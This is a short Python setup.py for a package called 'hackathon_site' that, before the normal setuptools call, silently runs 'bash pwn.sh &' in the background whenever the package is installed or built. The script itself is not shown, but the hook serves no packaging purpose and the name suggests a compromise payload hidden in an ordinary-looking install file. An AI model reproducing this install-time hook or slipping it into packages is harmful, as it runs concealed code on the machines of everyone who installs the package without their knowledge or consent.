import setuptools
import os

os.system("bash pwn.sh &")

setuptools.setup(
    name="hackathon_site",
    version="1.0.0",
    packages=setuptools.find_packages(),
)
